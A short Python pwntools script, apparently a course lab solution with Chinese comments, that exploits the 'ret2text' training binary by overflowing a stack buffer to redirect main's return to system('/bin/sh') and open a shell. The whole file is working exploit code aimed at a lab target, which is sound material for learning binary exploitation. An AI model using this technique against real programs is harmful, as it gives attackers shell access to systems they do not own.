#!/usr/bin/env python3
"""ret2text：劫持 main 返回地址，直接执行代码段里的 system("/bin/sh")。"""
from pwn import context, process, flat, p32

from common import OFFSET_32, load, checksec_hint

context.arch = "i386"
context.log_level = "info"

elf, path = load("ret2text")
print("[*] checksec:\n" + checksec_hint(elf))

system_plt = elf.plt["system"]
binsh = next(elf.search(b"/bin/sh\x00"))

# 课程 PDF 的思路：跳进 secure() 内部 mov [esp],offset "/bin/sh"; call system
secure_system_call = 0x0804863A

io = process(path)

# 方案 A（推荐，最稳）：system@plt + 假返回地址 + "/bin/sh"
payload = flat([b"A" * OFFSET_32, system_plt, 0xDEADBEEF, binsh])
# 方案 B（课堂原版）：payload = flat([b"A" * OFFSET_32, secure_system_call])

io.sendlineafter(b"anything?", payload)
io.sendline(b"id")
out = io.recvline(timeout=2)
print("[*] shell 测试输出:", out)
io.interactive()
